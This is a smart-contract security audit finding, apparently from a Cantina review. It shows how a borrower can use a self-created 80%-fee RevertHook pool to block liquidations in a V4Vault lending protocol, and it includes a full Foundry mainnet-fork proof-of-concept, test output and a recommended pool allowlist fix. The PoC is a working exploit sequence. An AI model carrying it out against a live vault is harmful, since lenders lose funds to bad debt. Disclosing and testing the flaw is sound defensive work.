# Anyone can create a high-fee RevertHook pool, use its position as collateral and borrow against a loan that cannot be liquidated

## Summary
The vault accepts any position whose pool uses an allowlisted hook, and anyone can create a RevertHook pool with any fixed swap fee. The oracle reverts whenever the position's own pool spot price is more than `maxPoolPriceDifference` (2%) away from the oracle price. A borrower who collateralizes a position from their own pool with an extreme fee (for example 80%) makes arbitrage of that pool unprofitable, so its price stops following the market. As soon as the market moves more than 2%, every valuation of the loan reverts and `liquidate` cannot be called. The only way to unblock it is to swap the pool price back through the attacker's own liquidity at an 80% fee, which costs more than the liquidation pays, and that cost is paid to the attacker as LP fees. Underwater loans stay open and become bad debt for the lenders.

## Finding Description
Anyone can initialize a Uniswap v4 pool with RevertHook and choose its fee freely, because `RevertHookCallbacks._afterInitialize` places no restriction on the pool key. When a position is deposited, the vault only checks that the pool's hook is allowlisted (`V4Vault._checkHookAllowed`). It never looks at the pool's fee, liquidity or creator. A borrower can therefore create a USDC/WETH RevertHook pool with an extreme fixed fee such as 80%, mint a position in it and borrow against that position like any other collateral.

The problem is how `V4Oracle` values such a position. Every valuation goes through `V4Oracle.getValue` → `_loadPositionState`. That function reads the spot price from `slot0` of the position's own pool and requires it to stay within `maxPoolPriceDifference` of the price derived from the oracle feeds.

[`V4Oracle.sol::_loadPositionState` L922-L935](https://cantina.xyz/code/e275368c-547d-4d91-a418-053ad31082a8/src/oracle/V4Oracle.sol?lines=922,935):

```solidity
(state.sqrtPriceX96, state.tick,,) = StateLibrary.getSlot0(poolManager, state.poolId);

// Get price data from chainlink feeds
(state.price0X96, state.cachedChainlinkReferencePriceX96) =
    _getReferenceTokenPriceX96(Currency.unwrap(state.currency0), state.cachedChainlinkReferencePriceX96);
(state.price1X96,) =
    _getReferenceTokenPriceX96(Currency.unwrap(state.currency1), state.cachedChainlinkReferencePriceX96);

// Check derived pool price for manipulation attacks
uint256 derivedPoolPriceX96 = FullMath.mulDiv(state.price0X96, Q96, state.price1X96);

// Current pool price
uint256 priceX96 = _priceX96FromSqrtPriceX96(state.sqrtPriceX96);
_requireMaxDifference(priceX96, derivedPoolPriceX96, maxPoolPriceDifference);
```

[`V4Oracle.sol::_requireMaxDifference` L861-L874](https://cantina.xyz/code/e275368c-547d-4d91-a418-053ad31082a8/src/oracle/V4Oracle.sol?lines=861,874):

```solidity
function _requireMaxDifference(uint256 priceX96, uint256 verifyPriceX96, uint16 maxDifferenceX10000) internal pure {
    ...
    uint256 difference = priceX96 >= verifyPriceX96 ? priceX96 - verifyPriceX96 : verifyPriceX96 - priceX96;

    if (FullMath.mulDiv(difference, 10000, verifyPriceX96) > maxDifferenceX10000) {
        revert PriceDifferenceExceeded();
    }
}
```

`maxPoolPriceDifference` is set to `200` (2%) in every deployment script. The check is meant to reject a pool price that has just been manipulated, and it assumes that arbitrage keeps a real pool within 2% of the market. That assumption does not hold for a pool the borrower created. The same pair trades in normal low-fee pools, so no trader, router or arbitrageur ever sends flow into an 80%-fee pool. Nothing moves its price, and it stays where the attacker initialized it whatever the market does. As soon as the market moves more than 2% against the collateral, the feeds are fresh and correct, but `_requireMaxDifference` reverts for every valuation of this position.

Liquidation depends on that valuation. `V4Vault.liquidate` checks health through `_checkLoanIsHealthy`, which calls `oracle.getValue`, so it reverts with `PriceDifferenceExceeded`; `loanInfo` reverts the same way.

The only way for a liquidator to get past the check is to swap the attacker's pool back within 2% of the oracle first, and the attacker makes that unprofitable. They place a second position outside the vault in the price range the push has to cross. To move the price, the liquidator has to swap through that liquidity and pay the 80% fee on everything sold into the pool, so the more liquidity the attacker places there, the more the push costs. The liquidation reward, on the other hand, is capped by the vault's liquidation penalty, a small fraction of the debt. The attacker sizes the blocking liquidity so that the push costs more than any reward, and no rational liquidator acts. The push is also a zero-sum transfer to the attacker: the blocking position is the only liquidity in the crossed range, so it receives the whole fee and takes the other side of the price move. Whatever a liquidator loses on the push is gained by the attacker, so the blocking capital is never at risk.

## Impact Explanation
High. Lenders lose funds through bad debt that the liquidation mechanism is designed to prevent.

The attacker deposits the collateral position from their own pool and borrows up to its full collateral value. From then on, the loan cannot be liquidated after any market move larger than 2%. This gives the attacker a free option paid for by the lenders:

- If the collateral token falls, the loan keeps losing value with no liquidation. Once the collateral is worth less than the debt, the attacker walks away with the borrowed assets and the vault is left with the shortfall as bad debt, socialized to all lenders.
- If the price recovers into the 2% band, the attacker repays and withdraws as usual.

The only way to force the liquidation is to push the price back first, which costs more than the liquidation returns, and that cost is paid to the attacker's blocking position.

The attack is repeatable with any number of loans and pools, so the total bad debt is limited only by the vault's borrow limits and available liquidity.

The oracle feeds in this scenario are fresh and correct; the revert comes only from a pool price the borrower controls, which is not the stale or missing feed case the team accepts for liquidation.

## Likelihood Explanation
High.

- Creating a Uniswap v4 pool with RevertHook is permissionless, and the fee is chosen freely by the creator.
- The vault accepts the position because it only checks the hook address.
- The only external condition is a market move larger than 2% against the collateral, which is routine for volatile assets such as ETH.
- The attacker's capital in the blocking position is not lost: it earns whatever a liquidator pays to push the price back.

## Proof of Concept
The test runs on a mainnet fork. It deploys a USDC vault accepting USDC and WETH as collateral, the RevertHook with its sidecars and controllers, allowlists the hook in the vault, and has a lender supply USDC. The attacker initializes a USDC/WETH RevertHook pool with an extreme fixed LP fee at the oracle price and mints two positions: `collateralNft`, a WETH-only range used as vault collateral, and `liquidationBlockerNft`, a USDC-only range kept outside the vault in the price range a price push-back has to cross. Neither position has any RevertHook automation configured (both stay at `MODE_NONE`), so the hook only acts as the pool's hook.

`test_highFeeOwnPoolBlocksLiquidation` deposits `collateralNft` and borrows its full collateral value. It then lowers the ETH price on both oracle sources (Chainlink and the Uniswap v3 TWAP); the attacker's pool price does not follow. It checks that `loanInfo` and `liquidate` both revert with `PriceDifferenceExceeded`. Next, acting as the liquidator, it swaps WETH into the attacker's pool through `unlockCallback` until the pool price is back inside the band, and records the cost of that push valued at the oracle price. The liquidation then succeeds, and the test asserts that the push cost is larger than the liquidation profit. Finally the attacker collects the fees of `liquidationBlockerNft`, and the test values that position (principal plus fees) at the same oracle price before and after the push. It asserts that the attacker's net gain equals the liquidator's push cost.

Create a new file `test/POC_HighFeeOwnPoolBlocksLiquidation.t.sol` and paste the code below into it:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import {console} from "forge-std/console.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {IERC721} from "@openzeppelin/contracts/token/ERC721/IERC721.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";

import {Currency} from "@uniswap/v4-core/src/types/Currency.sol";
import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {PoolIdLibrary} from "@uniswap/v4-core/src/types/PoolId.sol";
import {BalanceDelta} from "@uniswap/v4-core/src/types/BalanceDelta.sol";
import {SwapParams} from "@uniswap/v4-core/src/types/PoolOperation.sol";
import {IPositionManager} from "@uniswap/v4-periphery/src/interfaces/IPositionManager.sol";
import {IHooks} from "@uniswap/v4-core/src/interfaces/IHooks.sol";
import {IUnlockCallback} from "@uniswap/v4-core/src/interfaces/callback/IUnlockCallback.sol";
import {Hooks} from "@uniswap/v4-core/src/libraries/Hooks.sol";
import {StateLibrary} from "@uniswap/v4-core/src/libraries/StateLibrary.sol";
import {TickMath} from "@uniswap/v4-core/src/libraries/TickMath.sol";
import {FullMath} from "@uniswap/v4-core/src/libraries/FullMath.sol";
import {LiquidityAmounts} from "@uniswap/v4-periphery/src/libraries/LiquidityAmounts.sol";
import {LiquidityAmounts as CoreLiquidityAmounts} from "@uniswap/v4-core/test/utils/LiquidityAmounts.sol";
import {PositionInfo, PositionInfoLibrary} from "@uniswap/v4-periphery/src/libraries/PositionInfoLibrary.sol";

import {IVault} from "src/vault/interfaces/IVault.sol";
import {V4Vault} from "src/vault/V4Vault.sol";
import {InterestRateModel} from "src/vault/InterestRateModel.sol";
import {AggregatorV3Interface, IUniswapV3Pool} from "src/oracle/V4Oracle.sol";
import {Constants} from "src/shared/Constants.sol";
import {LiquidityCalculator} from "src/shared/math/LiquidityCalculator.sol";
import {RevertHook} from "src/RevertHook.sol";
import {RevertHookPositionActions} from "src/hook/RevertHookPositionActions.sol";
import {RevertHookAutoLeverageActions} from "src/hook/RevertHookAutoLeverageActions.sol";
import {RevertHookAutoLendActions} from "src/hook/RevertHookAutoLendActions.sol";
import {RevertHookMigrationActions} from "src/hook/RevertHookMigrationActions.sol";
import {RevertHookSwapActions} from "src/hook/RevertHookSwapActions.sol";
import {HookFeeController} from "src/hook/HookFeeController.sol";
import {HookRouteController} from "src/hook/HookRouteController.sol";
import {HookAuctionController} from "src/hook/HookAuctionController.sol";

import {V4ForkTestBase} from "./vault/support/V4ForkTestBase.sol";
import {EasyPosm} from "./utils/libraries/EasyPosm.sol";

contract POC_HighFeeOwnPoolBlocksLiquidation is V4ForkTestBase, IUnlockCallback {
    using EasyPosm for IPositionManager;
    using PositionInfoLibrary for PositionInfo;

    uint256 constant Q32 = 2 ** 32;
    uint256 constant Q64 = 2 ** 64;
    uint256 constant Q96 = 2 ** 96;

    uint24 constant ATTACK_POOL_FEE = 800_000; // 80%
    int24 constant ATTACK_POOL_TICK_SPACING = 60;
    uint256 constant PRICE_DROP_BPS = 1000; // ETH -10%

    V4Vault vault;
    RevertHook revertHook;
    HookFeeController feeController;

    address lender = makeAddr("lender");
    address attacker = makeAddr("attacker");

    PoolKey attackPoolKey;
    uint256 collateralNft;
    uint256 liquidationBlockerNft;

    function setUp() public override {
        super.setUp();

        // deploy a usdc/weth vault with USDC as asset, usdc collateral factor 85%, weth collateral factor 77.5%
        InterestRateModel irm = new InterestRateModel(0, Q64 * 5 / 100, Q64 * 109 / 100, Q64 * 80 / 100);
        vault = new V4Vault("Revert Lend usdc", "rlusdc", address(usdc), positionManager, irm, v4Oracle, weth);
        vault.setTokenConfig(address(usdc), uint32(Q32 * 850 / 1000), type(uint32).max);
        vault.setTokenConfig(address(weth), uint32(Q32 * 775 / 1000), type(uint32).max);
        vault.setLimits(0, 10_000_000e6, 10_000_000e6, 10_000_000e6, 10_000_000e6);
        vault.setReserveFactor(0);

        // deploy RevertHook and its sidecars
        _deployHook();
        revertHook.setVault(address(vault));
        vault.setTransformer(address(revertHook), true);
        v4Oracle.setHookFeeQuoter(address(revertHook), address(feeController));
        vault.setHookAllowList(address(revertHook), true);

        // lender supplies USDC to the vault
        deal(address(usdc), lender, 1_000_000e6);
        vm.startPrank(lender);
        usdc.approve(address(vault), type(uint256).max);
        vault.deposit(1_000_000e6, lender);
        vm.stopPrank();

        // attacker creates a USDC/WETH RevertHook pool with an 80% fixed (non-dynamic) swap fee at the oracle price
        attackPoolKey = PoolKey({
            currency0: Currency.wrap(address(usdc)),
            currency1: Currency.wrap(address(weth)),
            fee: ATTACK_POOL_FEE,
            tickSpacing: ATTACK_POOL_TICK_SPACING,
            hooks: IHooks(address(revertHook))
        });
        uint160 oracleSqrtPriceX96 = v4Oracle.getPoolSqrtPriceX96(address(usdc), address(weth));
        vm.prank(attacker);
        poolManager.initialize(attackPoolKey, oracleSqrtPriceX96);

        int24 tick = TickMath.getTickAtSqrtPrice(oracleSqrtPriceX96);
        int24 alignedTick = _getTickLower(tick, ATTACK_POOL_TICK_SPACING);

        // give the attacker USDC and WETH and approve the PositionManager through Permit2
        deal(address(weth), attacker, 1_000 ether);
        deal(address(usdc), attacker, 1_000_000e6);
        vm.startPrank(attacker);
        usdc.approve(address(permit2), type(uint256).max);
        IERC20(address(weth)).approve(address(permit2), type(uint256).max);
        permit2.approve(address(usdc), address(positionManager), type(uint160).max, type(uint48).max);
        permit2.approve(address(weth), address(positionManager), type(uint160).max, type(uint48).max);

        // collateralNft: WETH-only position at ETH prices above the current one, deposited into the vault to borrow
        uint128 collateralLiquidity = LiquidityAmounts.getLiquidityForAmount1(
            TickMath.getSqrtPriceAtTick(alignedTick - 6000), TickMath.getSqrtPriceAtTick(alignedTick), 5 ether
        );
        (collateralNft,) = positionManager.mint(
            attackPoolKey, alignedTick - 6000, alignedTick, collateralLiquidity,
            type(uint128).max, type(uint128).max, attacker, block.timestamp, ""
        );

        // liquidationBlockerNft: USDC-only position at ETH prices below the current one, kept outside the vault to make the push-back expensive and collect its fees
        uint128 liquidationBlockerLiquidity = LiquidityAmounts.getLiquidityForAmount0(
            TickMath.getSqrtPriceAtTick(alignedTick + ATTACK_POOL_TICK_SPACING),
            TickMath.getSqrtPriceAtTick(alignedTick + 6000),
            50_000e6
        );
        (liquidationBlockerNft,) = positionManager.mint(
            attackPoolKey, alignedTick + ATTACK_POOL_TICK_SPACING, alignedTick + 6000, liquidationBlockerLiquidity,
            type(uint128).max, type(uint128).max, attacker, block.timestamp, ""
        );
        vm.stopPrank();
    }

    function test_highFeeOwnPoolBlocksLiquidation() public {
        // attacker deposits collateralNft into the vault and borrows the full collateral value
        vm.startPrank(attacker);
        IERC721(address(positionManager)).approve(address(vault), collateralNft);
        vault.create(collateralNft, attacker);
        (,, uint256 collateralValue,,) = vault.loanInfo(collateralNft);
        vault.borrow(collateralNft, collateralValue);
        vm.stopPrank();
        console.log("borrowed USDC", collateralValue);

        // ETH drops 10% on Chainlink and the v3 TWAP; the attacker's pool price stays put because the 80% swap fee makes arbitrage unprofitable
        _mockEthPriceDrop(PRICE_DROP_BPS);
        uint160 oracleSqrtPriceX96 = v4Oracle.getPoolSqrtPriceX96(address(usdc), address(weth));
        (uint160 poolSqrtPriceX96,,,) = StateLibrary.getSlot0(poolManager, PoolIdLibrary.toId(attackPoolKey));
        assertLt(poolSqrtPriceX96, oracleSqrtPriceX96, "pool price did not follow the oracle");

        // liquidation is blocked by the pool/oracle deviation check
        IVault.LiquidateParams memory params = IVault.LiquidateParams({
            tokenId: collateralNft,
            amount0Min: 0,
            amount1Min: 0,
            recipient: address(this),
            deadline: block.timestamp,
            decreaseLiquidityHookData: ""
        });
        vm.expectRevert(Constants.PriceDifferenceExceeded.selector);
        vault.loanInfo(collateralNft);
        vm.expectRevert(Constants.PriceDifferenceExceeded.selector);
        vault.liquidate(params);

        // attacker's blocker position value at the oracle price before the push-back (no fees accrued yet)
        uint256 blockerValueBefore = _blockerPrincipalValue(oracleSqrtPriceX96);

        // liquidator pushes the pool price back to 1.5% below the oracle price (inside the 2% band)
        uint160 targetSqrtPriceX96 = uint160(
            FullMath.mulDiv(oracleSqrtPriceX96, Math.sqrt(985 * Q96 * Q96 / 1000), Q96)
        );
        deal(address(weth), address(this), 10_000 ether);
        (uint256 wethIn, uint256 usdcOut) =
            abi.decode(poolManager.unlock(abi.encode(targetSqrtPriceX96)), (uint256, uint256));
        uint256 pushCost = _wethValue(wethIn, oracleSqrtPriceX96) - usdcOut;
        console.log("push-back WETH in", wethIn);
        console.log("push-back USDC out", usdcOut);
        console.log("push-back cost (USDC)", pushCost);

        // liquidation now succeeds
        (uint256 debt,,, uint256 liquidationCost,) = vault.loanInfo(collateralNft);
        assertGt(debt, 0, "loan has no debt");
        deal(address(usdc), address(this), liquidationCost);
        usdc.approve(address(vault), liquidationCost);
        (uint256 amount0, uint256 amount1) = vault.liquidate(params);
        uint256 liquidationProfit = amount0 + _wethValue(amount1, oracleSqrtPriceX96) - liquidationCost;
        console.log("liquidation cost (USDC)", liquidationCost);
        console.log("liquidation profit (USDC)", liquidationProfit);

        // pushing the price back costs more than the liquidation pays
        assertGt(pushCost, liquidationProfit, "push-back is cheaper than the liquidation reward");

        // attacker collects the swap fees the liquidator paid into the blocker position
        vm.startPrank(attacker);
        BalanceDelta fees = positionManager.collect(liquidationBlockerNft, 0, 0, attacker, block.timestamp, "");
        vm.stopPrank();
        uint256 feeIncome = uint256(int256(fees.amount0())) + _wethValue(uint256(int256(fees.amount1())), oracleSqrtPriceX96);

        // attacker's blocker position value at the same oracle price after the push-back: principal + collected fees
        uint256 blockerValueAfter = _blockerPrincipalValue(oracleSqrtPriceX96) + feeIncome;
        uint256 attackerGain = blockerValueAfter - blockerValueBefore;
        console.log("attacker fee income (USDC)", feeIncome);
        console.log("attacker principal loss (USDC)", feeIncome - attackerGain);
        console.log("attacker net gain (USDC)", attackerGain);

        // the attacker's net gain equals what the liquidator lost on the push-back
        assertApproxEqRel(attackerGain, pushCost, 0.001e18, "push-back cost did not go to the attacker");
    }

    // liquidator's price push before liquidate(): sells WETH into the attacker's 80%-fee pool until its price
    // is back inside the oracle deviation band, then returns the WETH paid and USDC received to price the push
    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        uint160 sqrtPriceLimitX96 = abi.decode(data, (uint160));
        BalanceDelta delta = poolManager.swap(
            attackPoolKey,
            SwapParams({zeroForOne: false, amountSpecified: -int256(10_000 ether), sqrtPriceLimitX96: sqrtPriceLimitX96}),
            ""
        );
        uint256 wethIn = uint256(int256(-delta.amount1()));
        uint256 usdcOut = uint256(int256(delta.amount0()));
        poolManager.sync(attackPoolKey.currency1);
        IERC20(address(weth)).transfer(address(poolManager), wethIn);
        poolManager.settle();
        poolManager.take(attackPoolKey.currency0, address(this), usdcOut);
        return abi.encode(wethIn, usdcOut);
    }

    ////// helper function //////

    function _deployHook() internal {
        address hookFlags = address(
            uint160(
                Hooks.AFTER_INITIALIZE_FLAG | Hooks.BEFORE_SWAP_FLAG | Hooks.AFTER_SWAP_FLAG
                    | Hooks.BEFORE_ADD_LIQUIDITY_FLAG | Hooks.AFTER_ADD_LIQUIDITY_FLAG
                    | Hooks.BEFORE_REMOVE_LIQUIDITY_FLAG | Hooks.AFTER_REMOVE_LIQUIDITY_FLAG
                    | Hooks.AFTER_ADD_LIQUIDITY_RETURNS_DELTA_FLAG | Hooks.AFTER_REMOVE_LIQUIDITY_RETURNS_DELTA_FLAG
            ) ^ (0x4444 << 144)
        );
        LiquidityCalculator liquidityCalculator = new LiquidityCalculator();
        feeController = new HookFeeController(hookFlags, address(this), 200, 200);
        HookRouteController routeController = new HookRouteController(hookFlags);
        HookAuctionController auctionController = new HookAuctionController(hookFlags, poolManager);
        RevertHookSwapActions swapActions = new RevertHookSwapActions(poolManager, feeController);
        bytes memory constructorArgs = abi.encode(
            address(this),
            v4Oracle,
            feeController,
            auctionController,
            new RevertHookPositionActions(permit2, v4Oracle, liquidityCalculator, routeController, swapActions),
            new RevertHookAutoLeverageActions(permit2, v4Oracle, liquidityCalculator, routeController, swapActions),
            new RevertHookAutoLendActions(
                permit2, v4Oracle, liquidityCalculator, feeController, routeController, swapActions
            ),
            new RevertHookMigrationActions(permit2, v4Oracle, liquidityCalculator, routeController, swapActions)
        );
        deployCodeTo("RevertHook.sol:RevertHook", constructorArgs, hookFlags);
        revertHook = RevertHook(payable(hookFlags));
    }

    function _mockEthPriceDrop(uint256 dropBps) internal {
        // Chainlink ETH/USD answer scaled down, fresh timestamp
        (uint80 roundId, int256 answer, uint256 startedAt,, uint80 answeredInRound) =
            AggregatorV3Interface(CHAINLINK_ETH_USD).latestRoundData();
        vm.mockCall(
            CHAINLINK_ETH_USD,
            abi.encodeWithSelector(AggregatorV3Interface.latestRoundData.selector),
            abi.encode(roundId, answer * int256(10_000 - dropBps) / 10_000, startedAt, block.timestamp, answeredInRound)
        );

        // v3 USDC/WETH TWAP tick shifted by the same ratio (WETH per USDC goes up)
        uint32[] memory secondsAgos = new uint32[](2);
        secondsAgos[1] = ORACLE_TWAP_SECONDS;
        (int56[] memory tickCumulatives,) = IUniswapV3Pool(UNISWAP_V3_USDC_WETH).observe(secondsAgos);
        int24 twapTick = int24((tickCumulatives[0] - tickCumulatives[1]) / int56(uint56(ORACLE_TWAP_SECONDS)));
        int24 tickShift = TickMath.getTickAtSqrtPrice(uint160(Math.sqrt(Q96 * Q96 * 10_000 / (10_000 - dropBps))));
        int56[] memory mockedCumulatives = new int56[](2);
        mockedCumulatives[0] = tickCumulatives[0];
        mockedCumulatives[1] = tickCumulatives[0] - int56(twapTick + tickShift) * int56(uint56(ORACLE_TWAP_SECONDS));
        vm.mockCall(
            UNISWAP_V3_USDC_WETH,
            abi.encodeWithSelector(IUniswapV3Pool.observe.selector, secondsAgos),
            abi.encode(mockedCumulatives, new uint160[](2))
        );
    }

    // USDC value of the blocker position's principal (fees excluded) at the current pool price, WETH priced at valueSqrtPriceX96
    function _blockerPrincipalValue(uint160 valueSqrtPriceX96) internal view returns (uint256) {
        (, PositionInfo info) = positionManager.getPoolAndPositionInfo(liquidationBlockerNft);
        uint128 liquidity = positionManager.getPositionLiquidity(liquidationBlockerNft);
        (uint160 poolSqrtPriceX96,,,) = StateLibrary.getSlot0(poolManager, PoolIdLibrary.toId(attackPoolKey));
        (uint256 amount0, uint256 amount1) = CoreLiquidityAmounts.getAmountsForLiquidity(
            poolSqrtPriceX96,
            TickMath.getSqrtPriceAtTick(info.tickLower()),
            TickMath.getSqrtPriceAtTick(info.tickUpper()),
            liquidity
        );
        return amount0 + _wethValue(amount1, valueSqrtPriceX96);
    }

    // value of a WETH amount in USDC at the given WETH-per-USDC sqrt price
    function _wethValue(uint256 amount, uint160 sqrtPriceX96) internal pure returns (uint256) {
        return FullMath.mulDiv(FullMath.mulDiv(amount, Q96, sqrtPriceX96), Q96, sqrtPriceX96);
    }

    function _getTickLower(int24 tick, int24 tickSpacing) internal pure returns (int24) {
        int24 compressed = tick / tickSpacing;
        if (tick < 0 && tick % tickSpacing != 0) compressed--;
        return compressed * tickSpacing;
    }
}
```

Output:

```
  borrowed USDC 16735047416
  push-back WETH in 9888641510630605520
  push-back USDC out 8145126019
  push-back cost (USDC) 30290537497
  liquidation cost (USDC) 16735047416
  liquidation profit (USDC) 1242364530
  attacker fee income (USDC) 30748530813
  attacker principal loss (USDC) 457993316
  attacker net gain (USDC) 30290537497
```

The attacker borrows about 16,735 USDC. To unblock the liquidation, the liquidator has to sell about 9.89 WETH into the attacker's pool for only about 8,145 USDC, a push-back cost of about 30,291 USDC, while the liquidation itself earns only about 1,242 USDC, roughly 24 times less. The attacker's blocking position collects about 30,749 USDC in fees and loses about 458 USDC of principal on the price move, a net gain of about 30,291 USDC, exactly the liquidator's push-back cost.

## Recommendation
Do not accept every pool that uses an allowlisted hook as collateral. Only pools that have been reviewed (for example for fee level and liquidity) and added to an owner-managed pool allowlist should be accepted, checked alongside the hook allowlist when a position is deposited or reminted.

**`V4Vault.sol::_checkHookAllowed` L1739-L1744:**

```diff
+   mapping(PoolId => bool) public poolAllowList;

    function _checkHookAllowed(uint256 tokenId) internal view {
        (PoolKey memory poolKey,) = positionManager.getPoolAndPositionInfo(tokenId);
        if (!hookAllowList[address(poolKey.hooks)]) {
            revert HookNotAllowed();
        }
+       if (!poolAllowList[PoolIdLibrary.toId(poolKey)]) {
+           revert PoolNotAllowed();
+       }
    }
```
